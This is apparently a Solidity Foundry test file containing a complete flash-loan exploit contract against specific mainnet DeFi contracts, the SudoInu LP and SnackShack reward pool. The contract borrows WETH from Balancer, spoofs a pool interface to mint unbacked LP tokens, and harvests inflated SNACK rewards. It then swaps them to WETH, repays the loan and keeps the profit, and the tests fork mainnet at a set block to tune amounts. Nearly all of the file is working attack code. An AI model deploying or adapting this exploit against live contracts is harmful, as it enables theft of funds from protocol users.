// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import {Test, console2} from "forge-std/Test.sol";

interface IERC20F { function balanceOf(address) external view returns(uint256); function transfer(address,uint256) external returns(bool); function approve(address,uint256) external returns(bool); }
interface IWETH is IERC20F { function deposit() external payable; function withdraw(uint256) external; }
interface IFlashLoanRecipient { function receiveFlashLoan(IERC20F[] memory tokens, uint256[] memory amounts, uint256[] memory feeAmounts, bytes memory userData) external; }
interface IBalancerVault { function flashLoan(IFlashLoanRecipient recipient, IERC20F[] memory tokens, uint256[] memory amounts, bytes memory userData) external; }
interface ISudoInuLP { function onOwnershipTransfer(address) external; function approveTransferrer(address, address[] calldata) external; function balanceOf(address) external view returns(uint256); }
interface ISnackShack {
    struct UserInfo { uint256 amount; int256 rewardDebt; uint64 depositTimestamp; uint64 prevElapsed; }
    function userInfo(uint256,address) external view returns (UserInfo memory);
    function userMultiplier(uint256,address) external view returns(uint256);
    function massUpdatePools(uint256[] calldata) external;
    function deposit(uint256,uint256,address,bytes calldata) external payable;
    function harvest(uint256,address) external;
    function pendingSnacks(uint256,address) external view returns(uint256);
}
interface IUniPair { function getReserves() external view returns(uint112,uint112,uint32); function swap(uint256,uint256,address,bytes calldata) external; }

contract FlashAttack is IFlashLoanRecipient {
    address constant VAULT = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant LP_SELL = 0x8B6c5715a7C97E7ADf6a605351dDbd299F4EADA9;
    address constant SELL_CTRL = 0x9734059E17dFBa0bF071D26d063960c977E21565;
    address constant MC = 0x32E9BB1E0E03fdaC8131De202Be2f55AceDB349f;
    address constant SNACK = 0x93b743Fb12a2677adB13093f8eA8464A436DA008;
    address constant PAIR_SNACK_WETH = 0xe9E3803B70037BA6606F91b1be3065665D58E57E;
    address constant PAIR_XMON_SNACK = 0x6cca892667b10EebcE01e9302348EFAdEf51326C;
    address constant PAIR_XMON_WETH = 0x4bacAaAbe3e96959ddf3269D3092D5cea88fEFe9;
    address constant XMON = 0x3aaDA3e213aBf8529606924d8D1c55CbDc70Bf74;
    address constant SUDOINU_NFT = 0xA78c124B4F7368adDE6a74D32eD9C369fe016F20;
    address public immutable owner;
    event Log(string key, uint256 val);
    constructor() { owner = msg.sender; }
    function nft() external pure returns (address) { return SUDOINU_NFT; }
    function factory() external pure returns (address) { return 0xb16c1342E617A5B6E4b631EB114483FDB289c0A4; }
    function poolType() external pure returns (uint8) { return 2; }
    function bondingCurve() external pure returns (address) { return 0x432f962D8209781da23fB37b6B59ee15dE7d9841; }
    function getAllHeldIds() external pure returns (uint256[] memory) { return new uint256[](0); }
    function changeFee(uint96) external {}
    function changeDelta(uint128) external {}
    function changeSpotPrice(uint128) external {}
    function transferOwnership(address) external {}
    receive() external payable {}

    function start(uint256 amountWeth, uint256 splitBps) external {
        require(msg.sender == owner, "owner");
        IERC20F[] memory tokens = new IERC20F[](1);
        tokens[0] = IERC20F(WETH);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = amountWeth;
        IBalancerVault(VAULT).flashLoan(IFlashLoanRecipient(address(this)), tokens, amounts, abi.encode(amountWeth, splitBps));
    }

    function receiveFlashLoan(IERC20F[] memory tokens, uint256[] memory amounts, uint256[] memory feeAmounts, bytes memory userData) external override {
        require(msg.sender == VAULT, "vault");
        (uint256 amountWeth, uint256 splitBps) = abi.decode(userData, (uint256, uint256));
        emit Log("flash_fee", feeAmounts[0]);
        // unwrap WETH to ETH
        IWETH(WETH).withdraw(amountWeth);
        uint256 ethBal = address(this).balance;
        emit Log("eth_for_mint", ethBal);
        // mint unbacked LP against our ETH balance
        ISudoInuLP(LP_SELL).onOwnershipTransfer(address(this));
        uint256 lpAmt = ISudoInuLP(LP_SELL).balanceOf(address(this));
        emit Log("lp_minted", lpAmt);
        // wrap ETH back to WETH for repayment (keep it in contract)
        IWETH(WETH).deposit{value: address(this).balance}();
        address[] memory pairs = new address[](1);
        pairs[0] = address(this);
        ISudoInuLP(LP_SELL).approveTransferrer(SELL_CTRL, pairs);
        uint256[] memory pids = new uint256[](6);
        for (uint256 i = 0; i < 6; i++) pids[i] = i;
        ISnackShack(MC).massUpdatePools(pids);
        emit Log("mc_snack_after_mass", IERC20F(SNACK).balanceOf(MC));
        ISnackShack(MC).deposit(4, lpAmt, address(this), abi.encode(pairs));
        emit Log("pending_snack", ISnackShack(MC).pendingSnacks(4, address(this)));
        ISnackShack(MC).harvest(4, address(this));
        uint256 snackOut = IERC20F(SNACK).balanceOf(address(this));
        emit Log("snack_harvested", snackOut);
        uint256 toPair5 = snackOut * splitBps / 10000;
        uint256 toPair0 = snackOut - toPair5;
        if (toPair5 > 0) {
            IERC20F(SNACK).transfer(PAIR_SNACK_WETH, toPair5);
            (uint112 r0, uint112 r1,) = IUniPair(PAIR_SNACK_WETH).getReserves();
            uint256 out = uint256(toPair5) * 997 * uint256(r1) / (uint256(r0) * 1000 + uint256(toPair5) * 997);
            IUniPair(PAIR_SNACK_WETH).swap(0, out, address(this), "");
        }
        if (toPair0 > 0) {
            IERC20F(SNACK).transfer(PAIR_XMON_SNACK, toPair0);
            (uint112 r0, uint112 r1,) = IUniPair(PAIR_XMON_SNACK).getReserves();
            uint256 xmonOut = uint256(toPair0) * 997 * uint256(r0) / (uint256(r1) * 1000 + uint256(toPair0) * 997);
            IUniPair(PAIR_XMON_SNACK).swap(xmonOut, 0, address(this), "");
            IERC20F(XMON).transfer(PAIR_XMON_WETH, xmonOut);
            (uint112 x0, uint112 x1,) = IUniPair(PAIR_XMON_WETH).getReserves();
            uint256 out2 = uint256(xmonOut) * 997 * uint256(x1) / (uint256(x0) * 1000 + uint256(xmonOut) * 997);
            IUniPair(PAIR_XMON_WETH).swap(0, out2, address(this), "");
        }
        uint256 wethBal = IERC20F(WETH).balanceOf(address(this));
        emit Log("weth_after_swaps", wethBal);
        IERC20F(WETH).transfer(VAULT, amounts[0]);
        // Vault pulls amounts[0] after callback; profit remains
    }
}

contract FlashTest is Test {
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant MC = 0x32E9BB1E0E03fdaC8131De202Be2f55AceDB349f;
    address constant SNACK = 0x93b743Fb12a2677adB13093f8eA8464A436DA008;
    address constant ATTACKER = address(0xA11CE);
    function setUp() public {
        vm.createSelectFork(vm.envString("FORK_URL"), 26739841);
        vm.deal(ATTACKER, 10 ether);
    }
    function test_flash_1_70() public {
        vm.startPrank(ATTACKER);
        uint256 g0 = gasleft();
        FlashAttack a = new FlashAttack();
        uint256 deployGas = g0 - gasleft();
        uint256 g1 = gasleft();
        a.start(1.70 ether, 8600);
        uint256 attackGas = g1 - gasleft();
        vm.stopPrank();
        console2.log("deployGas", deployGas);
        console2.log("attackGas", attackGas);
        console2.log("profit WETH", IERC20F(WETH).balanceOf(address(a)));
        console2.log("MC snack left", IERC20F(SNACK).balanceOf(MC));
        ISnackShack.UserInfo memory ui = ISnackShack(MC).userInfo(4, address(a));
        console2.log("amount", ui.amount);
        console2.log("depositTimestamp", uint256(ui.depositTimestamp));
        console2.log("prevElapsed", uint256(ui.prevElapsed));
        console2.log("block.timestamp", block.timestamp);
        console2.log("userMultiplier now", ISnackShack(MC).userMultiplier(4, address(a)));
    }
    function test_flash_1_706() public {
        vm.startPrank(ATTACKER);
        FlashAttack a = new FlashAttack();
        a.start(1.7060 ether, 8600);
        vm.stopPrank();
        console2.log("1.706 profit WETH", IERC20F(WETH).balanceOf(address(a)));
        console2.log("MC snack left", IERC20F(SNACK).balanceOf(MC));
    }
}
